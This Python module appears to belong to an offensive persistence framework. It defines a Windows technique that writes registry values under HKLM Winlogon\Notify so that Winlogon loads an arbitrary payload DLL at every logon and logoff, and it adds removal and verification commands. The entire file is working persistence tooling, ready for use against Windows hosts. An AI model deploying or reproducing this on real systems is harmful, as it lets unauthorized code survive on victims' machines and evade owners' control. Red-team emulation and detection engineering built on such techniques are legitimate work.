"""Windows Winlogon Notify helper DLL persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import ShellStep, Step

WINLOGON_NOTIFY = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify"


class WinlogonTechnique(SairentoTechnique):
    id = "win-winlogon"
    name = "Winlogon Helper DLL (HKLM)"
    platform = "windows"
    privilege = "admin"
    difficulty = 4
    summary = "Registers a DLL under Winlogon\\Notify that Winlogon loads on logon/logoff events."
    params = [name_param(), payload_param(r"C:\Tools\payload.dll")]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        return no_quotes_newlines(params, ["payload"])

    def install_steps(self, ctx, params) -> List[Step]:
        key = f"{WINLOGON_NOTIFY}\\{params['name'].strip()}"
        payload = params["payload"]
        return [
            ShellStep(f'reg add "{key}" /v "DLLName" /t REG_SZ /d "{payload}" /f', "Set DLLName"),
            ShellStep(
                f'reg add "{key}" /v "Logon" /t REG_SZ /d "WinlogonLogonEvent" /f',
                "Set Logon event",
            ),
            ShellStep(
                f'reg add "{key}" /v "Logoff" /t REG_SZ /d "WinlogonLogoffEvent" /f',
                "Set Logoff event",
            ),
            ShellStep(f'reg add "{key}" /v "Shell" /t REG_SZ /d "1" /f', "Set Shell value"),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        key = f"{WINLOGON_NOTIFY}\\{params['name'].strip()}"
        return [
            ShellStep(
                f'reg delete "{key}" /f >nul 2>&1',
                "Delete Winlogon Notify key",
                ignore_error=True,
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        key = f"{WINLOGON_NOTIFY}\\{params['name'].strip()}"
        return [ShellStep(f'reg query "{key}" /v "DLLName" >nul 2>&1', "Query Winlogon Notify key")]
